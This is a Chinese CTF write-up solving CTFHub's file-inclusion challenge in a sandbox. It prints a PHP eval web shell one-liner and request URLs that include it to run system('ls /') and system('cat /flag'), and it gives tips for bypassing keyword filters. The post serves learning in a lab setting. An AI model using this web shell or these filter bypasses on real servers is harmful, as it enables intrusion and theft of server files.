---
layout: post
title: CTFHub文件包含Writeup
date: "2026-12-05 19:55:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, rce, web]
---

## 一、学习环境

- 靶机：CTFHub技能树RCE文件包含
- 地址：http://challenge-155b0fd556853c6f.sandbox.ctfhub.com:10800
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，文件包含
- 考点：include包含、关键字过滤绕过、命令执行

## 三、解题思路

页面用file参数做include，但对参数做了一次关键字判断：只要出现flag四个字母，就输出Hacker。

页面底部还给了一个shell.txt，内容是`<?php eval($_REQUEST["ctfhub"]);?>`。这个文件不含flag，可以正常包含。

包含它之后，请求里再带一个ctfhub参数，参数内容会被eval执行，等于拿到代码执行。

## 四、解题步骤

1、确认过滤。传`?file=/flag`，回显Hacker，说明关键字被拦。

2、读页面给的shell.txt，确认里面是eval一句话。

3、包含它并执行命令：

```
http://靶机/?file=shell.txt&ctfhub=system("ls /");
```

4、看到根目录有flag文件。

5、读内容：

```
http://靶机/?file=shell.txt&ctfhub=system("cat /flag");
```

6、拿到ctfhub{...}，提交。

## 五、踩坑记录

**坑一：直接包含/flag被拦**

现象：file写成/flag，只得到Hacker。

原因：程序先检查参数里有没有flag，再决定是否include。

解决：找一个名字不含flag的文件先包含，再借它的代码执行能力读目标。

**坑二：包含的文件不执行**

现象：包含普通txt看不到内容或者只当文本输出。

原因：文件里没有php标签，或者被当静态内容。

解决：选带php标签的文件，本题给的shell.txt正好合适。

**坑三：参数名写错**

现象：包含成功但命令没执行。

原因：shell.txt里读的是ctfhub参数，不是cmd。

解决：按文件里的变量名传参。

## 六、问题与解答

**问：文件包含为什么能变成命令执行。**

答：包含的文件里含php代码，解析器会执行它，等于你把代码送进了服务端执行环境。

**问：关键字过滤怎么绕。**

答：不直接传被拦的词，改成借道其它文件，或者用编码、拼接等方式让关键字不出现在参数里。

**问：include和require的区别。**

答：文件不存在时include只警告，require直接报错终止，利用思路一样。

## 七、总结

1、遇到关键字过滤，先看页面有没有提示可用的文件。
2、文件包含加一句话等于任意代码执行。
3、传参名要和被包含文件里的变量一致。
4、flag位置不固定，先ls再读。
